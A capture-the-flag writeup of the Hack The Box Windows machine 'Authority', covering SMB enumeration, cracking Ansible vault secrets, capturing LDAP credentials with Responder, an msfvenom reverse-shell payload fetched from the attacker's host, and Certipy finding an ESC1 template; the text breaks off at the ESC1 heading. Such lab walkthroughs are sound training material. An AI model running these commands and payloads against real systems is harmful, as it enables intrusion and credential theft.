---
title: 'HTB Authority: Windows AD Machine Writeup'
description: 'HTB Authority writeup: enumeration, AD attacks, privilege escalation and root.'
date: 2025-11-06
last_modified_at: 2025-11-06
categories:
- Walkthroughs
tags:
- htb
- walkthrough
- windows
- active-directory
- ansible2john
- kerberos
- secretsdump
- medium
author: Nab6eel
layout: post
image: /assets/img/posts/authority/cover.png
target_type: Machine
os: Windows
difficulty: Medium
---

Medium/Windows

# Rustscan

```
rustscan -a "$IP" -- -sCV -T4 -A
```

```
Open 10.129.93.183:53
Open 10.129.93.183:88
Open 10.129.93.183:80
Open 10.129.93.183:135
Open 10.129.93.183:139
Open 10.129.93.183:389
Open 10.129.93.183:464
Open 10.129.93.183:445
Open 10.129.93.183:593
Open 10.129.93.183:636
```

# Nmap

```
nmap 10.129.93.183 -sVC -T4 -Pn
```

```
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-05 11:04 EST
Nmap scan report for authority.htb (10.129.93.183)
Host is up (4.5s latency).
Not shown: 959 closed tcp ports (reset), 27 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-11-05 20:04:37Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2025-11-05T20:06:15+00:00; +3h59m58s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
|_ssl-date: 2025-11-05T20:06:12+00:00; +3h59m59s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2025-11-05T20:06:15+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2025-11-05T20:06:13+00:00; +3h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
8443/tcp open  ssl/http      Apache Tomcat (language: en)
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 2025-11-03T19:47:03
|_Not valid after:  2027-11-06T07:25:27
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
|_ssl-date: TLS randomness does not represent time
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_clock-skew: mean: 3h59m56s, deviation: 0s, median: 3h59m56s
| smb2-time:
|   date: 2025-11-05T20:05:37
|_  start_date: N/A
```

- There a web service in 8443

# Dig

```
┌──(kali㉿kali)-[~/htb/authority]
└─$  dig @10.129.93.183 any authority.htb

; <<>> DiG 9.20.15-1-Debian <<>> @10.129.93.183 any authority.htb
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 24098
;; flags: qr aa rd ra; QUERY: 1, ANSWER: 9, AUTHORITY: 0, ADDITIONAL: 3

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4000
;; QUESTION SECTION:
;authority.htb.                 IN      ANY

;; ANSWER SECTION:
authority.htb.          600     IN      A       10.129.229.56
authority.htb.          600     IN      A       10.129.229.30
authority.htb.          600     IN      A       10.129.93.183
authority.htb.          3600    IN      NS      authority.authority.htb.
authority.htb.          3600    IN      SOA     authority.authority.htb. hostmaster.htb.corp. 175 900 600 86400 3600
authority.htb.          600     IN      AAAA    dead:beef::24f
authority.htb.          600     IN      AAAA    dead:beef::a7
authority.htb.          600     IN      AAAA    dead:beef::fe67:a0f1:3983:e9a7
authority.htb.          600     IN      AAAA    dead:beef::9b6:e9f1:7b4c:1cf5

;; ADDITIONAL SECTION:
authority.authority.htb. 3600   IN      A       10.129.93.183
authority.authority.htb. 3600   IN      AAAA    dead:beef::9b6:e9f1:7b4c:1cf5

;; Query time: 771 msec
;; SERVER: 10.129.93.183#53(10.129.93.183) (TCP)
;; WHEN: Wed Nov 05 10:57:43 EST 2025
;; MSG SIZE  rcvd: 325
```

## PORT 8443

![Authority(/assets/img/posts/authority/image.png)

![Authority(/assets/img/posts/authority/image_1.png)

## SMB

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "" -p ""
SMB         10.129.79.36    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.79.36    445    AUTHORITY        [+] authority.htb\:

┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "" -p "" --shares
SMB         10.129.79.36    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.79.36    445    AUTHORITY        [+] authority.htb\:
SMB         10.129.79.36    445    AUTHORITY        [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

### Shares and Users

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "guest" -p "" --shares
SMB         10.129.79.36    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.79.36    445    AUTHORITY        [+] authority.htb\guest:
SMB         10.129.79.36    445    AUTHORITY        [*] Enumerated shares
SMB         10.129.79.36    445    AUTHORITY        Share           Permissions     Remark
SMB         10.129.79.36    445    AUTHORITY        -----           -----------     ------
SMB         10.129.79.36    445    AUTHORITY        ADMIN$                          Remote Admin
SMB         10.129.79.36    445    AUTHORITY        C$                              Default share
SMB         10.129.79.36    445    AUTHORITY        Department Shares
SMB         10.129.79.36    445    AUTHORITY        Development     READ
SMB         10.129.79.36    445    AUTHORITY        IPC$            READ            Remote IPC
SMB         10.129.79.36    445    AUTHORITY        NETLOGON                        Logon server share
SMB         10.129.79.36    445    AUTHORITY        SYSVOL                          Logon server share
```

- Got Development Share

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "guest" -p "" --users
SMB         10.129.79.36    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.79.36    445    AUTHORITY        [+] authority.htb\guest:
```

- No User Found from guest Account

### Development Share Access

```
──(kali㉿kali)-[~/htb/authority]
└─$ smbclient //10.129.79.36/Development -U 'guest'
Password for [WORKGROUP\guest]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Mar 17 09:20:38 2023
  ..                                  D        0  Fri Mar 17 09:20:38 2023
  Automation                          D        0  Fri Mar 17 09:20:40 2023

                5888511 blocks of size 4096. 1145137 blocks available
smb: \> cd Automation
smb: \Automation\> ls
  .                                   D        0  Fri Mar 17 09:20:40 2023
  ..                                  D        0  Fri Mar 17 09:20:40 2023
  Ansible                             D        0  Fri Mar 17 09:20:50 2023

                5888511 blocks of size 4096. 1146059 blocks available
smb: \Automation\> cd Ansible
smb: \Automation\Ansible\> ls
  .                                   D        0  Fri Mar 17 09:20:50 2023
  ..                                  D        0  Fri Mar 17 09:20:50 2023
  ADCS                                D        0  Fri Mar 17 09:20:48 2023
  LDAP                                D        0  Fri Mar 17 09:20:48 2023
  PWM                                 D        0  Fri Mar 17 09:20:48 2023
  SHARE
```

- It have many directorys so we download all to local system

### To skip smbclient download prompt

```
smb: \> recurse ON
smb: \> prompt off
smb: \> mget *
```

This will download all files in the directorys

```
┌──(kali㉿kali)-[~/…/Automation/Ansible/ADCS/defaults]
└─$ cat main.yml
---
# defaults file for ca

# set ca_init: 'yes' to create CA
ca_init: yes

# ca_own_root: 'yes' if you want to have yout own root CA.
# if no, set ca_certificate_path manually
ca_own_root: yes

# A passphrase for the CA key.
ca_passphrase: SuP3rS3creT

# The common name for the CA.
ca_common_name: authority.htb

# Other details for the CA.
ca_country_name: NL
ca_email_address: admin@authority.htb
ca_organization_name: htb
ca_organizational_unit_name: htb
ca_state_or_province_name: Utrecht
ca_locality_name: Utrecht
```

```
┌──(kali㉿kali)-[~/…/authority/Automation/Ansible/PWM]
└─$ cat ansible_inventory
ansible_user: administrator
ansible_password: Welcome1
ansible_port: 5985
ansible_connection: winrm
ansible_winrm_transport: ntlm
ansible_winrm_server_cert_validation: ignore
```

- Not working on winrm

```
┌──(kali㉿kali)-[~/…/Automation/Ansible/PWM/templates]
└─$ cat tomcat-users.xml.j2
<?xml version='1.0' encoding='cp1252'?>

<tomcat-users xmlns="http://tomcat.apache.org/xml" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
 xsi:schemaLocation="http://tomcat.apache.org/xml tomcat-users.xsd"
 version="1.0">

<user username="admin" password="T0mc@tAdm1n" roles="manager-gui"/>
<user username="robot" password="T0mc@tR00t" roles="manager-script"/>

</tomcat-users>
```

```
┌──(kali㉿kali)-[~/…/Automation/Ansible/PWM/defaults]
└─$ cat main.yml
---
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp
pwm_http_port: "{{ http_port }}"
pwm_https_port: "{{ https_port }}"
pwm_https_enable: true

pwm_require_ssl: false

pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          6134353663663462373265633832356663356239383039640a346431373431666433343434366139
          35653634376333666234613466396534343030656165396464323564373334616262613439343033
          6334326263326364380a653034313733326639323433626130343834663538326439636232306531
          3438

pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          3335616263326464633832376261306131303337653964350a363663623132353136346631396662
          38656432323830393339336231373637303535613636646561653637386634613862316638353530
          3930356637306461350a316466663037303037653761323565343338653934646533663365363035
          6531

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          3437333035366235613437373733316635313530326639330a643034623530623439616136363563
          34646237336164356438383034623462323531316333623135383134656263663266653938333334
          3238343230333633350a646664396565633037333431626163306531336336326665316430613566
          3764
```

```
┌──(kali㉿kali)-[~/…/Automation/Ansible/PWM/defaults]
└─$ ansible-vault decrypt main.yml

Vault password:
```

https://exploit-notes.hdks.org/exploit/cryptography/algorithm/ansible-vault-secret/

### Ansible2john

ansible2john works with one vault block at a time because each vault block corresponds to a separately encrypted piece of data. Your input must be single vault blocks, not concatenated data.

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ cat hash.txt
$ANSIBLE_VAULT;1.1;AES256
32666534386435366537653136663731633138616264323230383566333966346662313161326239
6134353663663462373265633832356663356239383039640a346431373431666433343434366139
35653634376333666234613466396534343030656165396464323564373334616262613439343033
6334326263326364380a653034313733326639323433626130343834663538326439636232306531
3438
$ANSIBLE_VAULT;1.1;AES256
31356338343963323063373435363261323563393235633365356134616261666433393263373736
3335616263326464633832376261306131303337653964350a363663623132353136346631396662
38656432323830393339336231373637303535613636646561653637386634613862316638353530
3930356637306461350a316466663037303037653761323565343338653934646533663365363035
6531
$ANSIBLE_VAULT;1.1;AES256
63303831303534303266356462373731393561313363313038376166336536666232626461653630
3437333035366235613437373733316635313530326639330a643034623530623439616136363563
34646237336164356438383034623462323531316333623135383134656263663266653938333334
3238343230333633350a646664396565633037333431626163306531336336326665316430613566
3764
```

## John

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nano hash1.yml

┌──(kali㉿kali)-[~/htb/authority]
└─$ ansible2john hash1.yml > ehash1.txt

┌──(kali㉿kali)-[~/htb/authority]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ehash1.txt
Using default input encoding: UTF-8
Loaded 1 password hash (ansible, Ansible Vault [PBKDF2-SHA256 HMAC-256 256/256 AVX2 8x])
Cost 1 (iteration count) is 10000 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
!@#$%^&*         (hash1.yml)
1g 0:00:00:17 DONE (2025-11-05 15:45) 0.05780g/s 2302p/s 2302c/s 2302C/s 051790..teamol
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(kali㉿kali)-[~/htb/authority]
└─$ nano hash2.yml

┌──(kali㉿kali)-[~/htb/authority]
└─$ ansible2john hash2.yml > ehash2.txt

┌──(kali㉿kali)-[~/htb/authority]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ehash2.txt
Using default input encoding: UTF-8
Loaded 1 password hash (ansible, Ansible Vault [PBKDF2-SHA256 HMAC-256 256/256 AVX2 8x])
Cost 1 (iteration count) is 10000 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
!@#$%^&*         (hash2.yml)
1g 0:00:00:18 DONE (2025-11-05 15:46) 0.05521g/s 2199p/s 2199c/s 2199C/s 051790..teamol
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

┌──(kali㉿kali)-[~/htb/authority]
└─$ nano hash3.yml

┌──(kali㉿kali)-[~/htb/authority]
└─$ ansible2john hash3.yml > ehash3.txt

┌──(kali㉿kali)-[~/htb/authority]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ehash3.txt
Using default input encoding: UTF-8
Loaded 1 password hash (ansible, Ansible Vault [PBKDF2-SHA256 HMAC-256 256/256 AVX2 8x])
Cost 1 (iteration count) is 10000 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
!@#$%^&*         (hash3.yml)
1g 0:00:00:17 DONE (2025-11-05 15:47) 0.05714g/s 2276p/s 2276c/s 2276C/s 051790..teamol
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

- For all three hashes we got same password !@#$%^&*

- Now we got vault pass, now need access the hash through valuth pass to getting password

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ cat hash1.yml | ansible-vault decrypt
Vault password:
Decryption successful
svc_pwm
┌──(kali㉿kali)-[~/htb/authority]
└─$ cat hash2.yml | ansible-vault decrypt
Vault password:
Decryption successful
pWm_@dm!N_!23
┌──(kali㉿kali)-[~/htb/authority]
└─$ cat hash3.yml | ansible-vault decrypt
Vault password:
Decryption successful
DevT3st@123
```

- We got account name svc_pwn

- 2 Password

### Login as svc_pwm

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "10.129.43.73" -u "svc_pwm" -p 'pWm_@dm!N_!23'
SMB         10.129.43.73    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None)
SMB         10.129.43.73    445    AUTHORITY        [+] authority.htb\svc_pwm:pWm_@dm!N_!23 (Guest)

┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "10.129.43.73" -u "svc_pwm" -p 'DevT3st@123'
SMB         10.129.43.73    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.43.73    445    AUTHORITY        [+] authority.htb\svc_pwm:DevT3st@123 (Guest)
```

No Acess found.

- We can try to use those creds on port 8443 Web

![Authority(/assets/img/posts/authority/image_2.png)

- When trying access we got this error

- We can try to access cconfiguration manger witho nly password

![Authority(/assets/img/posts/authority/image_3.png)

- pWm_@dm!N_!23 We got Access

![Authority(/assets/img/posts/authority/image_4.png)

### Configuration editor Access through same password

![Authority(/assets/img/posts/authority/image_5.png)

![Authority(/assets/img/posts/authority/image_6.png)

- Username Found : svc_ldap

- We can add link to our self and capture the request using responder

- We can do a NTLM relay attack

![Authority(/assets/img/posts/authority/image_7.png)

- Send request over Responder server with unencrypted way port 389 and Run Test LDAP Profile

### Responder Capture

```
sudo responder -I tun0
```

```
[+] Listening for events...

[LDAP] Cleartext Client   : 10.129.43.73
[LDAP] Cleartext Username : CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
[LDAP] Cleartext Password : lDaP_1n_th3_cle4r!
[*] Skipping previously captured cleartext password for CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
```

- Found User name and Password

- UserName : svc_ldap Password : lDaP_1n_th3_cle4r!

## Acess as svc_ldap

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "svc_ldap" -p 'lDaP_1n_th3_cle4r!'
SMB         10.129.43.73    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.43.73    445    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r!
```

### Users and Shares

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "svc_ldap" -p 'lDaP_1n_th3_cle4r!' --shares
SMB         10.129.43.73    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.43.73    445    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r!
SMB         10.129.43.73    445    AUTHORITY        [*] Enumerated shares
SMB         10.129.43.73    445    AUTHORITY        Share           Permissions     Remark
SMB         10.129.43.73    445    AUTHORITY        -----           -----------     ------
SMB         10.129.43.73    445    AUTHORITY        ADMIN$                          Remote Admin
SMB         10.129.43.73    445    AUTHORITY        C$                              Default share
SMB         10.129.43.73    445    AUTHORITY        Department Shares READ
SMB         10.129.43.73    445    AUTHORITY        Development     READ
SMB         10.129.43.73    445    AUTHORITY        IPC$            READ            Remote IPC
SMB         10.129.43.73    445    AUTHORITY        NETLOGON        READ            Logon server share
SMB         10.129.43.73    445    AUTHORITY        SYSVOL          READ            Logon server share

┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc smb "$IP" -u "svc_ldap" -p 'lDaP_1n_th3_cle4r!' --users
SMB         10.129.43.73    445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.43.73    445    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r!
SMB         10.129.43.73    445    AUTHORITY        -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.129.43.73    445    AUTHORITY        Administrator                 2023-07-05 14:35:34 0       Built-in account for administering the computer/domain
SMB         10.129.43.73    445    AUTHORITY        Guest                         2023-03-17 13:22:56 0       Built-in account for guest access to the computer/domain
SMB         10.129.43.73    445    AUTHORITY        krbtgt                        2022-08-09 22:54:01 0       Key Distribution Center Service Account
SMB         10.129.43.73    445    AUTHORITY        svc_ldap                      2022-08-11 01:29:31 0
SMB         10.129.43.73    445    AUTHORITY        [*] Enumerated 4 local users: HTB
```

- We got Access on Department Shares

### Wirm access

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ nxc winrm "$IP" -u "svc_ldap" -p 'lDaP_1n_th3_cle4r!'
WINRM       10.129.43.73    5985   AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 (name:AUTHORITY) (domain:authority.htb)
WINRM       10.129.43.73    5985   AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r! (Pwn3d!)
```

This is user have winrm access

## Shell as svc_ldap : User.txt

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ evil-winrm -i "$IP" -u "svc_ldap" -p 'lDaP_1n_th3_cle4r!'

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> dir

    Directory: C:\Users\svc_ldap\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        11/6/2025   7:01 AM             34 user.txt
```

# Privilage Escalation

### MSFVENOM Staged Payload

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST="$IP" LPORT=6666 -f exe -o shell.exe
```

Run a python Server

```
Invoke-WebRequest -Uri "https://example.com/path/to/yourfile.zip" -OutFile "C:\Downloads\yourfile.zip"
```

```
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> Invoke-WebRequest -Uri "http://10.10.16.30:8000/shell.exe" -OutFile "C:\Users\svc_ldap\Desktop\shell.exe"
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> dir

    Directory: C:\Users\svc_ldap\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        11/6/2025   8:44 AM           7680 shell.exe
```

## METASPLOIT

```
msf exploit(multi/handler) > options

Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.16.30      yes       The listen address (an interface may be specified)
   LPORT     6666             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Wildcard Target

View the full module info with the info, or info -d command.
```

```
msf exploit(multi/handler) > [*] Meterpreter session 1 opened (10.10.16.30:6666 -> 10.129.43.73:59211) at 2025-11-06 04:49:27 -0500
sessions -i 1
[*] Starting interaction with 1...

meterpreter >
```

### Local Exploit Suggester

```
msf post(multi/recon/local_exploit_suggester) > exploit
[*] 10.129.43.73 - Collecting local exploits for x64/windows...
/usr/share/metasploit-framework/lib/rex/proto/ldap.rb:13: warning: already initialized constant Net::LDAP::WhoamiOid
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/net-ldap-0.20.0/lib/net/ldap.rb:344: warning: previous definition of WhoamiOid was here
[*] 10.129.43.73 - 222 exploit checks are being tried...
[+] 10.129.43.73 - exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/bypassuac_dotnet_profiler: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/bypassuac_sdclt: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/bypassuac_sluihijack: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2020_1048_printerdemon: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2020_1337_printerdemon: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2022_21882_win32k: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2022_21999_spoolfool_privesc: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2024_30085_cloud_files: The target appears to be vulnerable.
[+] 10.129.43.73 - exploit/windows/local/cve_2024_30088_authz_basep: The target appears to be vulnerable. Version detected: Windows Server 2019. Revision number detected: 4645
[+] 10.129.43.73 - exploit/windows/local/cve_2024_35250_ks_driver: The target appears to be vulnerable. ks.sys is present, Windows Version detected: Windows Server 2019
[+] 10.129.43.73 - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated.
[*] Running check method for exploit 49 / 49
[*] 10.129.43.73 - Valid modules for session 2:
============================

 #   Name                                                           Potentially Vulnerable?  Check Result
 -   ----                                                           -----------------------  ------------
 1   exploit/windows/local/bypassuac_comhijack                      Yes                      The target appears to be vulnerable.
 2   exploit/windows/local/bypassuac_dotnet_profiler                Yes                      The target appears to be vulnerable.
 3   exploit/windows/local/bypassuac_sdclt                          Yes                      The target appears to be vulnerable.
 4   exploit/windows/local/bypassuac_sluihijack                     Yes                      The target appears to be vulnerable.
 5   exploit/windows/local/cve_2020_1048_printerdemon               Yes                      The target appears to be vulnerable.
 6   exploit/windows/local/cve_2020_1337_printerdemon               Yes                      The target appears to be vulnerable.
 7   exploit/windows/local/cve_2022_21882_win32k                    Yes                      The target appears to be vulnerable.
 8   exploit/windows/local/cve_2022_21999_spoolfool_privesc         Yes                      The target appears to be vulnerable.
 9   exploit/windows/local/cve_2024_30085_cloud_files               Yes                      The target appears to be vulnerable.
 10  exploit/windows/local/cve_2024_30088_authz_basep               Yes                      The target appears to be vulnerable. Version detected: Windows Server 2019. Revision number detected: 4645
 11  exploit/windows/local/cve_2024_35250_ks_driver                 Yes                      The target appears to be vulnerable. ks.sys is present, Windows Version detected: Windows Server 2019
 12  exploit/windows/local/ms16_032_secondary_logon_handle_privesc  Yes                      The service is running, but could not be validated.
```

- 12 exploit suggestions

12 exploits not working

### RUSTHOUND

```
rusthound -d authority.htb -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' --zip --ldaps
```

![Authority(/assets/img/posts/authority/image_8.png)

- User is part of CERTIFICATE SERVICE DCOM ACCESS

- We can check for vulnerable certificates

### Certipy-ad -vuln

```
certipy-ad find -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.43.73 -vulnerable -enabled
```

```
┌──(kali㉿kali)-[~/htb/authority]
└─$ cat 20251106052047_Certipy.txt
Certificate Authorities
  0
    CA Name                             : AUTHORITY-CA
    DNS Name                            : authority.authority.htb
    Certificate Subject                 : CN=AUTHORITY-CA, DC=authority, DC=htb
    Certificate Serial Number           : 2C4E1F3CA46BBDAF42A1DDE3EC33A6B4
    Certificate Validity Start          : 2023-04-24 01:46:26+00:00
    Certificate Validity End            : 2123-04-24 01:56:25+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : AUTHORITY.HTB\Administrators
      Access Rights
        ManageCa                        : AUTHORITY.HTB\Administrators
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        ManageCertificates              : AUTHORITY.HTB\Administrators
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Enroll                          : AUTHORITY.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : CorpVPN
    Display Name                        : Corp VPN
    Certificate Authorities             : AUTHORITY-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollmentCheckUserDsCertificate
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Encrypting File System
                                          Secure Email
                                          Client Authentication
                                          Document Signing
                                          IP security IKE intermediate
                                          IP security use
                                          KDC Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 20 years
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2023-03-24T23:48:09+00:00
    Template Last Modified              : 2023-03-24T23:48:11+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : AUTHORITY.HTB\Domain Computers
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : AUTHORITY.HTB\Administrator
        Full Control Principals         : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Owner Principals          : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Dacl Principals           : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
        Write Property Enroll           : AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
    [+] User Enrollable Principals      : AUTHORITY.HTB\Domain Computers
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

https://angelica.gitbook.io/hacktricks/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation

# ESC1

```
┌──(kali㉿kali)-[~/htb/authority]
